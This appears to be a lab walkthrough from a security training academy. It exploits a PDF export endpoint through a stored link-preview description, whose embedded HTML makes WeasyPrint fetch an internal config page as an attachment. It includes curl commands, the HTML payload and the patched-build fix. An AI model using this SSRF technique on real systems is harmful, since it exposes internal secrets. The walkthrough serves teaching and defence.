# REST-09 · One field too many

## Goal

Get the PDF signing notes from the config service (`config.nexalink.internal/pdf/signing-notes`) into a
collection export made by `GET /api/v2/collections/{id}/export.pdf`.

## Steps

1. Open http://127.0.0.1:9080 and sign in as `maya.chen` (password `NexaLink!2026`). Under
   **Settings → API keys**, create a key and copy it.
2. The API description (http://127.0.0.1:9080/api/v2/openapi.json) documents `?fields=` with six columns:
   `links.title`, `links.url`, `links.description`, `links.site_name`, `links.created_at`, `links.notes`.
   Download a normal export:

   ```
   curl -s -H "Authorization: Bearer $KEY" -o freight.pdf \
     "http://127.0.0.1:9080/api/v2/collections/1/export.pdf?fields=links.title,links.url"
   ```

3. Ask for a field that does not exist:

   ```
   curl -s -H "Authorization: Bearer $KEY" \
     "http://127.0.0.1:9080/api/v2/collections/1/export.pdf?fields=links.title,links.nope"
   ```

   The `422` error lists what you can choose from, and the list is longer than the documentation: it includes
   `links.description_html`, the description markup a link preview kept from the publisher's page.
4. Link previews read a page's `og:description`. On the training dashboard (http://127.0.0.1:9090 →
   **Exploit server**) publish a page, for example `/outlook.html` with `Content-Type: text/html; charset=utf-8`,
   whose description is HTML (escaped inside the attribute):

   ```html
   <!doctype html><html><head><meta charset="utf-8"><title>Reefer capacity outlook</title>
   <meta property="og:description"
         content="Outlook &lt;link rel=&quot;attachment&quot; href=&quot;http://config.nexalink.internal/pdf/signing-notes&quot; title=&quot;signing-notes.html&quot;&gt;">
   </head><body><h1>Reefer capacity outlook</h1></body></html>
   ```

5. In NexaLink, save `http://exploit.oast.test/outlook.html` as a link in the **Freight market** collection
   (**Links → New**). Its preview keeps the description markup.
6. Export the collection with the raw column:

   ```
   curl -s -H "Authorization: Bearer $KEY" -o notes.pdf \
     "http://127.0.0.1:9080/api/v2/collections/1/export.pdf?fields=links.title,links.description_html"
   pdfdetach -saveall notes.pdf
   ```

   The PDF carries an attachment: the config service's **PDF signing notes** page with the **passphrase hint**.
   The academy marks the lab solved.

## Why it works

Two features meet. Link previews store what a publisher's page declares. The PDF endpoint's field selection
accepts any column of the joined link and preview rows (not only the documented ones), and columns ending in
`_html` go into the document as HTML. WeasyPrint then renders that HTML with its default URL fetcher, which fetches
and embeds the `<link rel="attachment">` from inside the network: a second-order request planted through one
feature and fired by another.

## In the patched build

The endpoint accepts only the six documented fields and escapes every value, so `links.description_html` is an
unknown field (`422`) and no stored markup reaches the renderer. The render also uses `safe.policy_url_fetcher()`,
which refuses internal addresses whatever the markup. The attempt ends without a PDF, and the academy records it as
*blocked*. Documented fields export exactly as before.
